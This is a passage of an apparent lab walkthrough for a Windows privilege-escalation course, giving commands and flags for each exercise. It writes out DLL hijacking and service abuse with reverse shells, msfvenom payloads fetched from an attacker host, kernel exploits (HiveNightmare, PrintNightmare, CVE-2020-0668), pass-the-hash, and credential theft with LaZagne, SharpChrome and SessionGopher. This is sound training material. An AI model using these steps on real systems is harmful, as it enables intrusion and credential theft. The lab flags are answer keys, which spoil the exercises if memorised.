We will select the last path:
‘C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll’
And copy our malicious dll file there

[img: Figure 38.1 — Lab execution and output verification (Page 38)]
Figure 38.1 — Lab execution and output verification (Page 38)

[img: Figure 38.2 — Lab execution and output verification (Page 38)]
Figure 38.2 — Lab execution and output verification (Page 38)

[img: Figure 38.3 — Lab execution and output verification (Page 38)]
Figure 38.3 — Lab execution and output verification (Page 38)

```
1
cp C:\Users\sarah\Documents\srrstr.dll C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dl
```

l

We are ready to execute the dll, first let’s open a netcat listener on the pwnbox:

```
1
nc -lnvp 4444
```

When the listener is active, let’s execute the executable
‘SystemPropertiesAdvanced.exe’ with the command
C:\Windows\SysWOW64\SystemPropertiesAdvanced.exe
‘SystemPropertiesAdvanced.exe’ is 32bit auto elevating binary, which executing
the dll in its functions. On execution, we don’t see any output:

But on the pwnbox:

We have a shell!
All we have to do is to get the flag from the reverse shell (which is a cmd so its
color is black):

```
1
type C:\Users\sarah\Desktop\flag.txt
```

[img: Figure 39.1 — Lab execution and output verification (Page 39)]
Figure 39.1 — Lab execution and output verification (Page 39)

[img: Figure 39.2 — Lab execution and output verification (Page 39)]
Figure 39.2 — Lab execution and output verification (Page 39)

[img: Figure 39.3 — Lab execution and output verification (Page 39)]
Figure 39.3 — Lab execution and output verification (Page 39)

[img: Figure 39.4 — Lab execution and output verification (Page 39)]
Figure 39.4 — Lab execution and output verification (Page 39)

[img: Figure 39.5 — Lab execution and output verification (Page 39)]
Figure 39.5 — Lab execution and output verification (Page 39)

### Weak Permissions

Lab Question (Page 40): Escalate privileges on the target host using the techniques demonstrated in this section. Submit the contents of the flag in the WeakPerms folder on the Administrator Desktop.

Flag / Answer: `Aud1t_th0se_s3rv1ce_p3rms!`

#### Technical Methodology & Exploit Execution:

First, we RDP login to the target windows machine with the provided
credentials.
Now, we will use the tool ‘SharpUp’ to enumerate ACL (Access control list) –
the tool will check for service binaries suffering from weak ACLs, those we can

```
1
exploit.
```

For that, we will open Powershell on ‘C:\Tools’ (where ‘SharpUp’ is built in,
within the target machine), and run the command:
.\SharpUp.exe audit
command is used to run an audit of the system to identify potential security
issues and misconfigurations. ‘audit’ is a parameter passed to the executable
that triggers the audit functionality.
Here are some of its functions:

Now let’s see the command’s output in the target machine:

[img: Figure 40.1 — Lab execution and output verification (Page 40)]
Figure 40.1 — Lab execution and output verification (Page 40)

#### Technical Methodology & Exploit Execution:

```
1
icacls "C:\Program Files (x86)\PCProtect\SecurityService.exe"
```

using the ‘icacls’ tool to check the the ‘ACL’ (Access Control List) of the service

Everyone has full access rights for the binary, including writing access.

Now – let’s confirm that the service runs on system privileges, we will use the
command:

```
1
cmd /c "sc qc SecurityService"
```

the service runs with SYSTEM privileges:

[img: Figure 41.1 — Lab execution and output verification (Page 41)]
Figure 41.1 — Lab execution and output verification (Page 41)

[img: Figure 41.2 — Lab execution and output verification (Page 41)]
Figure 41.2 — Lab execution and output verification (Page 41)

[img: Figure 41.3 — Lab execution and output verification (Page 41)]
Figure 41.3 — Lab execution and output verification (Page 41)

[img: Figure 42.1 — Lab execution and output verification (Page 42)]
Figure 42.1 — Lab execution and output verification (Page 42)

[img: Figure 42.2 — Lab execution and output verification (Page 42)]
Figure 42.2 — Lab execution and output verification (Page 42)

[img: Figure 42.3 — Lab execution and output verification (Page 42)]
Figure 42.3 — Lab execution and output verification (Page 42)

#### Technical Methodology & Exploit Execution:

```
1
cmd /c "sc start SecurityService"
```

the command’s output may say failed, but on the listener we have shell, let’s
see we have system privilege shell with ‘whoami’:

We are system!
Let’s get the flag:

```
1
type C:\Users\sarah\Desktop\ WeakPerms\flag.txt
```

Method 2:
When we first run:
.\SharpUp.exe audit
We have also detected the Modifiable service ‘WindscribeService’.

[img: Figure 43.1 — Lab execution and output verification (Page 43)]
Figure 43.1 — Lab execution and output verification (Page 43)

[img: Figure 43.2 — Lab execution and output verification (Page 43)]
Figure 43.2 — Lab execution and output verification (Page 43)

[img: Figure 43.3 — Lab execution and output verification (Page 43)]
Figure 43.3 — Lab execution and output verification (Page 43)

Let’s open cmd on ‘C:\Tools’ and check its accesses with ‘accesschk.exe’:
accesschk.exe /accepteula -quvcw WindscribeService
with the flag info of:

And let’s see the output:

All Authenticated users have ‘SERVICE_ALL_ACCESS’ on the service, meaning
anyone can do anything on it.

Next we run

```
1
net localgroup administrators
```

to check what users belong to ‘administrators’ group, and confirm out user
(‘htb-student’) is not there on the list (because we haven’t done anything yet):

Our ‘htb-student’ is not here.

[img: Figure 44.1 — Lab execution and output verification (Page 44)]
Figure 44.1 — Lab execution and output verification (Page 44)

[img: Figure 44.2 — Lab execution and output verification (Page 44)]
Figure 44.2 — Lab execution and output verification (Page 44)

[img: Figure 44.3 — Lab execution and output verification (Page 44)]
Figure 44.3 — Lab execution and output verification (Page 44)

#### Technical Methodology & Exploit Execution:

```
1
sc config WindscribeService binpath="cmd /c net localgroup administrators htb-student /add"
```

then we restart the service:

```
1
2
sc stop WindscribeService
sc start WindscribeService
```

the service starting had failed because the provided input path was obviously
invalid during configuration, but the command has been executed, let’s confirm
‘htb-student’ addition to administrators:

```
1
net localgroup administrators
```

then we logout (‘shutdown /l’) and in again (using RDP), and we can take the
flag from the Administrator’s Desktop\WeakPerms:

[img: Figure 45.1 — Lab execution and output verification (Page 45)]
Figure 45.1 — Lab execution and output verification (Page 45)

[img: Figure 45.2 — Lab execution and output verification (Page 45)]
Figure 45.2 — Lab execution and output verification (Page 45)

[img: Figure 45.3 — Lab execution and output verification (Page 45)]
Figure 45.3 — Lab execution and output verification (Page 45)

[img: Figure 45.4 — Lab execution and output verification (Page 45)]
Figure 45.4 — Lab execution and output verification (Page 45)

### Kernel Exploits

Lab Question (Page 46): Try out the 3 examples in this section to escalate privileges to NT AUTHORITY\SYSTEM on the target host. Submit the contents of the flag on the Administrator Desktop.

Flag / Answer: `D0nt_fall_b3h1nd_0n_Patch1ng!`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the windows target machine.
Now we will use several approaches to escalate privileges.
Method 1: we will use this CVE-2021-36934 HiveNightmare exploit that allows
any user to access the registry data regardless of privilege (normally
administrative privilege are required to access the registry in windows)
We have the tool already built in, within the target machine, in path ‘C:\Tools’.
Its called ‘CVE-2021-36934.exe’, let’s use it:
.\ CVE-2021-36934.exe

We get access to the dumped hashed credentials, the marked credential is the
Administrator NTLM hash.
Can we use it to smb login to the machine via ‘pass the hash’ technique and get
the flag:
On the pwnbox, run the command:

```
1
smbclient.py INLANEFREIGHT/administrator@<target-IP> -hashes
```

:7796ee39fd3a9c3a1844556115ae1a54
using smbclient tool to smb connect to the target machine, using the
Administrator’s NTLM hash captured with the ‘HiveKnightmare’.

[img: Figure 46.1 — Lab execution and output verification (Page 46)]
Figure 46.1 — Lab execution and output verification (Page 46)

We will be presented with smb CLI (in successful login):
in it we will enter the commands:
shares

```
1
use C$ get Users\Administrator\Desktop\flag.txt
```

The the commands are executed, we will have the flag in our user’s home
directory on pwnbox (the ‘get’ commands performs the download’),
Let’s cat it:

Method 2: we will use CVE-2020-0668 - A Trivial Privilege Escalation Bug in
Windows Service Tracing.
We will have the CVE-2020-0668 directory already built in, in ‘C:\Tools’
(however it can be downloaded from here):

We will use the exploit to write to the service ‘maintenanceservice’.

[img: Figure 47.1 — Lab execution and output verification (Page 47)]
Figure 47.1 — Lab execution and output verification (Page 47)

[img: Figure 47.2 — Lab execution and output verification (Page 47)]
Figure 47.2 — Lab execution and output verification (Page 47)

[img: Figure 47.3 — Lab execution and output verification (Page 47)]
Figure 47.3 — Lab execution and output verification (Page 47)

[img: Figure 47.4 — Lab execution and output verification (Page 47)]
Figure 47.4 — Lab execution and output verification (Page 47)

#### Technical Methodology & Exploit Execution:

```
1
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<attacker-IP> LPORT=4444 -f exe > maintenanceservice.exe
```

*port value is already built-in for ‘4444’. *
When done, we will confirm generation with ‘ls’ command:

[img: Figure 48.1 — Lab execution and output verification (Page 48)]
Figure 48.1 — Lab execution and output verification (Page 48)

[img: Figure 48.2 — Lab execution and output verification (Page 48)]
Figure 48.2 — Lab execution and output verification (Page 48)

Now we have to transfer the file from attacker pwnbox to target windows (to
‘htb-student’ desktop, using python server:

```
1
python -m http.server 8080
```

initialize server on pwnbox
We will download 2 copies of the file (section instructions, and I tried the
method without it (one copy for both purposes – didn’t work)):

```
1
iwr -uri http://10.10.15.241:8080/maintenanceservice.exe -outfile maintenanceservice.exe
```

```
1
iwr -uri http://10.10.15.241:8080/maintenanceservice.exe -outfile maintenanceservice2.exe
```

at the end of the transfer, we ls on the windows target machine to confirm exe
existence:

Now that our malicious ‘maintenanceservice.exe’ is ready on the target
machine, we will set metasploit listener on pwnbox in advance with the
settings:

[img: Figure 49.1 — Lab execution and output verification (Page 49)]
Figure 49.1 — Lab execution and output verification (Page 49)

[img: Figure 49.2 — Lab execution and output verification (Page 49)]
Figure 49.2 — Lab execution and output verification (Page 49)

#### Technical Methodology & Exploit Execution:

C:\Tools\CVE-2020-0668\CVE-2020-0668.exe C:\Users\htb-
student\Desktop\maintenanceservice.exe “C:\Program Files
(x86)\Mozilla Maintenance Service\maintenanceservice.exe”

Let’s check our permissions now with:

```
1
icacls "c:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"
```

Now our user ‘htb-student’ has full permissions (‘F’) over the executable, that
includes writing permissions as well.
The exploit basically ‘transferred’ our permissions (which are full) from the
malicious ‘maintenanceservice.exe’ (which be brought to the target machine,
and obviously we would have full permissions over it) to the original
‘maintenanceservice.exe’.
Now we can out right overwrite the original ‘maintenanceservice2.exe’ without
own malicious ‘maintenanceservice.exe’.
*this is why we needed 2 copies, the exploit used on the first copy, and the
second is being copied to the target path (the exploit corrupted somehow the
first copy)
We will use the command:

[img: Figure 50.1 — Lab execution and output verification (Page 50)]
Figure 50.1 — Lab execution and output verification (Page 50)

[img: Figure 50.2 — Lab execution and output verification (Page 50)]
Figure 50.2 — Lab execution and output verification (Page 50)

```
1
cp C:\Users\htb-student\Desktop\maintenanceservice2.exe "c:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"
```

to copy the malicious exe to the original one, overwrite it.

Then we are ready to initiate the reverse shell, we will run

```
1
cmd /c 'net start MozillaMaintenance'
```

and on the pwnbox listener, we will have a reverse shell:

enter the command ‘hashdump’, and we will get the user’s hashes, including
the administrator:

From here we proceed in the same manner as method 1.
*note, this method sucks, avoid using it on real scenario, the shell turns off
after few seconds and its impossible to get the flag directly from it (the shell
will not recognize the path). *

[img: Figure 51.1 — Lab execution and output verification (Page 51)]
Figure 51.1 — Lab execution and output verification (Page 51)

[img: Figure 51.2 — Lab execution and output verification (Page 51)]
Figure 51.2 — Lab execution and output verification (Page 51)

#### Technical Methodology & Exploit Execution:

```
1
ls \\localhost\pipe\spoolss
```

the vulnerability requires the existence of spooler service, the command above
checks its existence (if it doesn’t exists, we will get ‘path does not exists’ error):

Ok it exists
Now we can use the command:

```
1
Set-ExecutionPolicy Bypass -Scope Process
```

To bypass execution policy (select ‘A’ – Yes to All):

Now we can run the exploit (reminder – the tool is provided for us in ‘c:\Tools’),
with the commands:

```
1
2
Import-Module .\CVE-2021-1675.ps1
Invoke-Nightmare -NewUser "jonsnow" -NewPassword "yigrette" -DriverName "PrintIt"
```

To use the exploit to generate a new user ‘jonsnow’ with administrative
privilege (and belongs to the administrators group):

[img: Figure 52.1 — Lab execution and output verification (Page 52)]
Figure 52.1 — Lab execution and output verification (Page 52)

[img: Figure 52.2 — Lab execution and output verification (Page 52)]
Figure 52.2 — Lab execution and output verification (Page 52)

[img: Figure 52.3 — Lab execution and output verification (Page 52)]
Figure 52.3 — Lab execution and output verification (Page 52)

Let’s confirm the user ‘jonsnow’ was indeed added, and belongs to
administrators:

```
1
net user jonsnow
```

Success!
*we can also run

```
1
net localgroup administrators
```

for absolute certainty:

*
Ok, let’s logout from the user (‘shutdown /l’), and rdp using jonsnow credentials

```
1
xfreerdp /v:<Target-IP> /u:jonsnow /p:yigrette /dynamic-resolution
```

[img: Figure 53.1 — Lab execution and output verification (Page 53)]
Figure 53.1 — Lab execution and output verification (Page 53)

[img: Figure 53.2 — Lab execution and output verification (Page 53)]
Figure 53.2 — Lab execution and output verification (Page 53)

[img: Figure 53.3 — Lab execution and output verification (Page 53)]
Figure 53.3 — Lab execution and output verification (Page 53)

When attempting to enter the ‘Administrator’ folder, we will be prompted with
this message:

Enter continue, we will get access.
And then all we have left to do is to open the flag within the ‘Desktop’ folder.

[img: Figure 54.1 — Lab execution and output verification (Page 54)]
Figure 54.1 — Lab execution and output verification (Page 54)

[img: Figure 54.2 — Lab execution and output verification (Page 54)]
Figure 54.2 — Lab execution and output verification (Page 54)

[img: Figure 54.3 — Lab execution and output verification (Page 54)]
Figure 54.3 — Lab execution and output verification (Page 54)

### Vulnerable Services

Lab Question (Page 55): Work through the steps above to escalate privileges on the target system using the Druva inSync flaw. Submit the contents of the flag in the VulServices folder on the Administrator Desktop.

Flag / Answer: `Aud1t_th0se_th1rd_paRty_s3rvices!`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the target windows machine with the
provided credentials.
When its done, we will begin with enumerating installed applications to get a
lay of the land, we will use the command:

```
1
wmic product get name
```

we will get these results:

We can observe among ordinary Windows 10 applications, the application of
‘Druva inSync 6.6.3’.
The ‘Druva inSync 6.6.3’ is vulnerable to CVE-2020-5752, we can use this

```
1
exploit, the exploit is built-in, in the target machine on 'C:\Tools' as 'Druva.ps1'.
```

Now, the service itself is used for ‘Druva inSync simplifies backup, archival,
compliance, and device management’, and on default is running on port 6064.
We can confirm that with the sequence of commands:

```
1
netstat -ano | findstr 6064
```

to determine the process that uses port 6064:

We have PID 3456 listening, let’s investigate it with the command:
get-process -Id 3456

[img: Figure 55.1 — Lab execution and output verification (Page 55)]
Figure 55.1 — Lab execution and output verification (Page 55)

[img: Figure 55.2 — Lab execution and output verification (Page 55)]
Figure 55.2 — Lab execution and output verification (Page 55)

#### Technical Methodology & Exploit Execution:

‘Invoke-PowerShellTcp -Reverse -IPAddress 10.10.15.241 -Port 4444’:

Where ‘10.10.15.241’ is the attacking box IP , and port 4444 will be used for the
reverse shell.

And on the built-in ‘Druva.ps1’ exploit on ‘C:\Tools’ – in here:

[img: Figure 56.1 — Lab execution and output verification (Page 56)]
Figure 56.1 — Lab execution and output verification (Page 56)

[img: Figure 56.2 — Lab execution and output verification (Page 56)]
Figure 56.2 — Lab execution and output verification (Page 56)

[img: Figure 56.3 — Lab execution and output verification (Page 56)]
Figure 56.3 — Lab execution and output verification (Page 56)

[img: Figure 56.4 — Lab execution and output verification (Page 56)]
Figure 56.4 — Lab execution and output verification (Page 56)

We will place our attacking IP for python temporary server, and port 8080 for
that purpose.
Now, Let’s initiate nc listener on the attacking pwnbox, port 4444:

```
1
nc -lnvp 4444
```

And initiate python server on port 8080:

```
1
python -m http.server 8080
```

When both netcat and python server are reay - we run the exploit on the target
machine:
.\Druva.ps1
And we have a shell!

Let’s cat the flag within ‘VulServices’ folder:

```
1
cat C:\Users\Administrator\Desktop\VulServices\flag.txt
```

*the command’s background color is sea-blue as it is powershell. *

[img: Figure 57.1 — Lab execution and output verification (Page 57)]
Figure 57.1 — Lab execution and output verification (Page 57)

[img: Figure 57.2 — Lab execution and output verification (Page 57)]
Figure 57.2 — Lab execution and output verification (Page 57)

[img: Figure 57.3 — Lab execution and output verification (Page 57)]
Figure 57.3 — Lab execution and output verification (Page 57)

[img: Figure 57.4 — Lab execution and output verification (Page 57)]
Figure 57.4 — Lab execution and output verification (Page 57)

[img: Figure 57.5 — Lab execution and output verification (Page 57)]
Figure 57.5 — Lab execution and output verification (Page 57)

### Credential Hunting

Lab Question (Page 58): Search the file system for a file containing a password. Submit the password as your answer.

Flag / Answer: `Pr0xyadm1nPassw0rd!`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the target windows machine with the
provided credentials.
The hint of the question advices us to conduct a search from ‘C:\Users’, so
that’s what we are going to do.
So from ‘C:\Users’, powershell, run the command:
findstr /SIM /C:”password” *.txt *.ini *.cfg *.config *.xml
the command will search for the word “password” in files with specified
extensions within a directory and its subdirectories, with the following
parameters:

And for the output:

After some scrolling to the end…

[img: Figure 58.1 — Lab execution and output verification (Page 58)]
Figure 58.1 — Lab execution and output verification (Page 58)

[img: Figure 58.2 — Lab execution and output verification (Page 58)]
Figure 58.2 — Lab execution and output verification (Page 58)

[img: Figure 58.3 — Lab execution and output verification (Page 58)]
Figure 58.3 — Lab execution and output verification (Page 58)

Lab Question (Page 59): Connect as the bob user and practice decrypting the credentials in the pass.xml file. Submit the contents of the flag.txt on the desktop once you are done.

Flag / Answer: `3ncryt10n_w0nt_4llw@ys_s@v3_y0u`

#### Technical Methodology & Exploit Execution:

gc ‘Public\Documents\settings.xml’ | Select-String password
the command will display the lines which contains the word ‘password’

We can the line which containing the password’s value amongst those lines.

Lab Question: Connect as the bob user and practice decrypting the credentials in the pass.xml file. Submit the contents of the flag.txt on the desktop once you are done.

Flag / Answer: `3ncryt10n_w0nt_4llw@ys_s@v3_y0u`

#### Technical Methodology & Exploit Execution:

For this question we will RDP login with the provided credentials of
‘bob’ to the target machine.
While the flag can be just grabbed from the desktop,let’s run the necessary
commands on powershell anyway.
First – here is ‘pass.xml’ within ‘C:\Scripts’:

We have this encrypted password of ‘bob’.
Now – let’s run the following powershell commands:

[img: Figure 59.1 — Lab execution and output verification (Page 59)]
Figure 59.1 — Lab execution and output verification (Page 59)

[img: Figure 59.2 — Lab execution and output verification (Page 59)]
Figure 59.2 — Lab execution and output verification (Page 59)

$encryptedPassword = Import-Clixml -Path
‘C:\scripts\pass.xml’

$decryptedPassword =
$encryptedPassword.GetNetworkCredential().Password

```
1
echo $decryptedPassword
```

Due to ‘DPAPI’ mechanism, the password can only be encrypted by the same
user on the same computer they were created on.

Either way the flag is on the user ‘bob’s desktop for the taking…

[img: Figure 60.1 — Lab execution and output verification (Page 60)]
Figure 60.1 — Lab execution and output verification (Page 60)

### Other Files

Lab Question (Page 61): Using the techniques shown in this section, find the cleartext password for the bob_adm user on the target system.

Flag / Answer: `1qazXSW@3edc!`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to our target windows machine with the
provided credentials.
Method 1: Now, running a systemwide search for ‘password’ will yield too
many results, too much to work with.
Let’s search instead for the user itself – ‘bob_adm’. We will search in ‘C:\Users’:

```
1
Get-ChildItem -Path C:\Users -Recurse -ErrorAction SilentlyContinue -Force | Select-String -Pattern "bob_adm" -ErrorAction SilentlyContinue | ForEach-Object { $_; ""; }
```

The command will recursively search for the string ‘bob_adm’, in ‘C:\Users’,
while disregarding error messages, and forcing search as well (searching hidden
files and folders), and the last part ‘ForEach-Object { $_; “”; }’ is for create a
spacing between the results for more comfortable view:

We can locate the passwords within ‘Microsoft StickyNotes, which – from the
section:
‘People often use the StickyNotes app on Windows workstations to save passwords and
other information, not realizing it is a database file. This file is located
at C:\Users``\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\Local
State\plum.sqlite and is always worth searching for and examining.'

Method 2: within ‘C:\Tools’ there is a folder of ‘PSSQLite’, a collection of tools
that can be used to extract data from StickyNotes application:

[img: Figure 61.1 — Lab execution and output verification (Page 61)]
Figure 61.1 — Lab execution and output verification (Page 61)

We will use the tool ‘PSSQLite.psd1’ – let’s open powershell in that path, and run the sequence of commands:

```
1
Set-ExecutionPolicy Bypass -Scope Process
```

Select ‘A’ for ‘Yes to all’ prompt (ignore the red note below):

Then:

```
1
Import-Module .\PSSQLite.psd1
```

Enter ‘R’ for ‘Run once’ for all prompts:

Then:
$db = ‘C:\Users\htb-
student\AppData\Local\Packages\Microsoft.MicrosoftStickyNote
s_8wekyb3d8bbwe\LocalState\plum.sqlite’

```
1
Invoke-SqliteQuery -Database $db -Query "SELECT Text FROM Note" | ft -wrap
```

Our result will be displayed:

[img: Figure 62.1 — Lab execution and output verification (Page 62)]
Figure 62.1 — Lab execution and output verification (Page 62)

[img: Figure 62.2 — Lab execution and output verification (Page 62)]
Figure 62.2 — Lab execution and output verification (Page 62)

[img: Figure 62.3 — Lab execution and output verification (Page 62)]
Figure 62.3 — Lab execution and output verification (Page 62)

[img: Figure 62.4 — Lab execution and output verification (Page 62)]
Figure 62.4 — Lab execution and output verification (Page 62)

### Further Credential Theft

Lab Question (Page 63): Using the techniques covered in this section, retrieve the sa password for the SQL01.inlanefreight.local user account.

Flag / Answer: `S3cret_db_p@ssw0rd!`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the target machine (‘WINLPE-SRV01’) with
the provided credentials, in this question the credentials username is ‘jordan’.
Now, on ‘C:\Tools’ we are being provided with the tool ‘LaZagne’, whose
purpose is to extract passwords from the machine from variety of locations and
software with variety of methods:
‘we can run the LaZagne tool in an attempt to retrieve credentials from a wide variety of
software. Such software includes web browsers, chat clients, databases, email, memory
dumps, various sysadmin tools, and internal password storage mechanisms (i.e., Autologon,
Credman, DPAPI, LSA secrets, etc.). The tool can be used to run all modules, specific
modules (such as databases), or against a particular piece of software (i.e., OpenVPN). The
output can be saved to a standard text file or in JSON format. Let’s take it for a spin.’
Let’s open powershell on ‘C:\Tools’, and run the command:
.\lazagne.exe all

Investigating further..

[img: Figure 63.1 — Lab execution and output verification (Page 63)]
Figure 63.1 — Lab execution and output verification (Page 63)

Lab Question (Page 64): Which user has credentials stored for RDP access to the WEB01 host?

Flag / Answer: `amanda`

#### Technical Methodology & Exploit Execution:

for this question we will re-login with the credentials of ‘htb-student’
(which are provided for us in the section).
We will go to the same ‘C:\Tools’ path, and open powershell, and run the same
.\lazagne.exe all
Command:
However from ‘htb-student’ point of view (permissions and privileges), we
were able to obtain the login value ‘amanda’ to WEB01, among other results.

*The powershell command ‘cmd /c “cmdkey /list”’ will also find the answer. *

[img: Figure 64.1 — Lab execution and output verification (Page 64)]
Figure 64.1 — Lab execution and output verification (Page 64)

[img: Figure 64.2 — Lab execution and output verification (Page 64)]
Figure 64.2 — Lab execution and output verification (Page 64)

Lab Question (Page 65): Find and submit the password for the root user to access https://vc01.inlanefreight.local/ui/login

Flag / Answer: `ILVCadm1n1qazZAQ!`

#### Technical Methodology & Exploit Execution:

we will use the tool ‘SharpChrome’ (also in ‘C:\Tools’) to retrieve
cookies and other login values from the chrome browser data (which are stored
locally), we will run the command:
.\SharpChrome.exe logins /unprotect
And we will have the result:

Lab Question: Enumerate the host and find the password for ftp.ilfreight.local

Flag / Answer: `Ftpuser!`

#### Technical Methodology & Exploit Execution:

We will use the tool ‘SessionGopher’:
‘We can use SessionGopher to extract saved PuTTY, WinSCP, FileZilla, SuperPuTTY, and
RDP credentials. The tool is written in PowerShell and searches for and decrypts saved
login information for remote access tools. It can be run locally or remotely. It searches
the HKEY_USERS hive for all users who have logged into a domain-joined (or standalone) host and searches for and decrypts any saved session information it can find. It can also be run to search drives for PuTTY private key files (.ppk), Remote Desktop (.rdp), and RSA

```
1
(.sdtid) files.'
```

We will run the commands:

```
1
Import-Module .\SessionGopher.ps1
```

```
1
Invoke-SessionGopher -Target WINLPE-SRV01
```

[img: Figure 65.1 — Lab execution and output verification (Page 65)]
Figure 65.1 — Lab execution and output verification (Page 65)

And the password to the host ‘ftp’ will be found there.

[img: Figure 66.1 — Lab execution and output verification (Page 66)]
Figure 66.1 — Lab execution and output verification (Page 66)

### Citrix Breakout

Lab Question (Page 67): Submit the user flag from C:\Users\pmorgan\Downloads

Flag / Answer: `CitR1X_Us3R_Esc@p3`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the target machine with the provided
credentials.
Now, the RDP will not log us in to the usual Windows machine but to some
weird Linux machine:

We go to application → Web Browser

Fire fox will be opened, in there -  we will go to the URL:
`http://humongousretail.com/remote/`

[img: Figure 67.1 — Lab execution and output verification (Page 67)]
Figure 67.1 — Lab execution and output verification (Page 67)

[img: Figure 67.2 — Lab execution and output verification (Page 67)]
Figure 67.2 — Lab execution and output verification (Page 67)

The loading might take some time…
When loaded  - we will have install button, click it:

When done installed, we will be requested to confirm download – when the
download is complete, enter ‘Continue’:

Then we will be presented with a login window:

[img: Figure 68.1 — Lab execution and output verification (Page 68)]
Figure 68.1 — Lab execution and output verification (Page 68)

[img: Figure 68.2 — Lab execution and output verification (Page 68)]
Figure 68.2 — Lab execution and output verification (Page 68)

[img: Figure 68.3 — Lab execution and output verification (Page 68)]
Figure 68.3 — Lab execution and output verification (Page 68)

[img: Figure 68.4 — Lab execution and output verification (Page 68)]
Figure 68.4 — Lab execution and output verification (Page 68)

The credentials are:
‘Username: pmorgan
Password: Summer1Summer!
Domain: htb.local’
When successfully logged in, we will be shown this box ‘Default’ – click it:

A launch file will be downloaded:

Ok let’s go to downloads, extract the installation tar.gz file:

[img: Figure 69.1 — Lab execution and output verification (Page 69)]
Figure 69.1 — Lab execution and output verification (Page 69)

[img: Figure 69.2 — Lab execution and output verification (Page 69)]
Figure 69.2 — Lab execution and output verification (Page 69)

[img: Figure 69.3 — Lab execution and output verification (Page 69)]
Figure 69.3 — Lab execution and output verification (Page 69)

And when extracted – we hit the launch file:

When ready, we will have this window:

The real windows target machine, which is windows 7 – is ready.
Let’s open the file explorer, when we go to ‘Computer’:

[img: Figure 70.1 — Lab execution and output verification (Page 70)]
Figure 70.1 — Lab execution and output verification (Page 70)

[img: Figure 70.2 — Lab execution and output verification (Page 70)]
Figure 70.2 — Lab execution and output verification (Page 70)

We see there are no drives.
Attempting to enter ‘Downloads’ at the menu to the left, will give us this:

Neither attempting to enter the path manually:

Well what we do have? Paint.

[img: Figure 71.1 — Lab execution and output verification (Page 71)]
Figure 71.1 — Lab execution and output verification (Page 71)

[img: Figure 71.2 — Lab execution and output verification (Page 71)]
Figure 71.2 — Lab execution and output verification (Page 71)

[img: Figure 71.3 — Lab execution and output verification (Page 71)]
Figure 71.3 — Lab execution and output verification (Page 71)

The MS paint interacts with the file system, includes the C:\ drive, let’s use that.
On paint, let’s select ‘File → Open’:

Now, in here we can enter to the File name the UNC (Universal naming
convention) path: ‘\127.0.0.1\c$\users\pmorgan’ (its like when used in smb
service or other cases), and on the selection box to the right select ‘All Files’:

[img: Figure 72.1 — Lab execution and output verification (Page 72)]
Figure 72.1 — Lab execution and output verification (Page 72)

[img: Figure 72.2 — Lab execution and output verification (Page 72)]
Figure 72.2 — Lab execution and output verification (Page 72)

[img: Figure 72.3 — Lab execution and output verification (Page 72)]
Figure 72.3 — Lab execution and output verification (Page 72)

Then select enter:

We go to Downloads, right click on the flag, select ‘Open with → Notepad’:

[img: Figure 73.1 — Lab execution and output verification (Page 73)]
Figure 73.1 — Lab execution and output verification (Page 73)

[img: Figure 73.2 — Lab execution and output verification (Page 73)]
Figure 73.2 — Lab execution and output verification (Page 73)

[img: Figure 73.3 — Lab execution and output verification (Page 73)]
Figure 73.3 — Lab execution and output verification (Page 73)

Lab Question (Page 74): Submit the Administrator’s flag from C:\Users\Administrator\Desktop

Flag / Answer: `C1tr!x_3sC@p3_@dm!n`

#### Technical Methodology & Exploit Execution:

before we be begin, let’s remind we have 3 machines – the pwnbox,
the linux machine we RDP to (in this section it called ‘ACADEMY-CITRIX-ATTCK’
– we will refer it as ‘ACA’ in this solution), and the windows target machine we
connected from the ‘ACA’.
Now, in the ‘ACA’ we have Tools directory in htb-student home’s directory
(‘~/Tools’):

Where we are several tools and scripts.
We will have to transfer them to the Windows target machine, in ‘ACA’ in the
path ‘/home/htb-student/.local/bin/’ we have smbserver.py.
So, on ACA, on ‘~/Tools’ – run the command:

```
1
2
sudo /home/htb-student/.local/bin/smbserver.py -smb2support
share $(pwd)
```

we will also need the ‘ACA’ IP , it can be obtain with ‘ifconfig’.
Ok let’s run the smb server:

Now to the windows machine → paint → File → Open, enter on ‘File name’:
‘\10.13.38.95\share’ and on the select box to the right ‘All Files’:

[img: Figure 74.1 — Lab execution and output verification (Page 74)]
Figure 74.1 — Lab execution and output verification (Page 74)

[img: Figure 74.2 — Lab execution and output verification (Page 74)]
Figure 74.2 — Lab execution and output verification (Page 74)

We can not copy the files to the windows machine (due to the file’s explorer
restrictions).
What we can do, is to run the ‘pwn.exe’ and use that to copy the files. We will
right click on ‘pwn.exe’ → open, and then we will have security warning:

We select ‘Run’:

A terminal is opened, we can use that to copy the files from the ‘ACA’ smb
server to the windows machine in ‘pmorgan’ (our user)’s desktop.
We will run the commands:

```
1
2
cd C:\Users\pmorgan\Desktop
powershell -ep bypass
```

[img: Figure 75.1 — Lab execution and output verification (Page 75)]
Figure 75.1 — Lab execution and output verification (Page 75)

[img: Figure 75.2 — Lab execution and output verification (Page 75)]
Figure 75.2 — Lab execution and output verification (Page 75)

[img: Figure 75.3 — Lab execution and output verification (Page 75)]
Figure 75.3 — Lab execution and output verification (Page 75)

Now we have powershell to ‘pmorgan’ desktop.
Let’s copy the files from ‘ACA’ to ‘pmorgan’ desktop:
xcopy “\10.13.38.95\share* “ .\

We run the commands:

```
1
2
Import-Module .\PowerUp.ps1
Write-UserAddMSI
```

This function facilitates the creation of an .msi file directly on the desktop:

To install UserAdd.msi tool

Let’s run it:
.\UserAdd.msi

And we will be opened with ‘add Users’ box, let’s create a user and add it to the
administrators group:

[img: Figure 76.1 — Lab execution and output verification (Page 76)]
Figure 76.1 — Lab execution and output verification (Page 76)

[img: Figure 76.2 — Lab execution and output verification (Page 76)]
Figure 76.2 — Lab execution and output verification (Page 76)

[img: Figure 76.3 — Lab execution and output verification (Page 76)]
Figure 76.3 — Lab execution and output verification (Page 76)

[img: Figure 76.4 — Lab execution and output verification (Page 76)]
Figure 76.4 — Lab execution and output verification (Page 76)

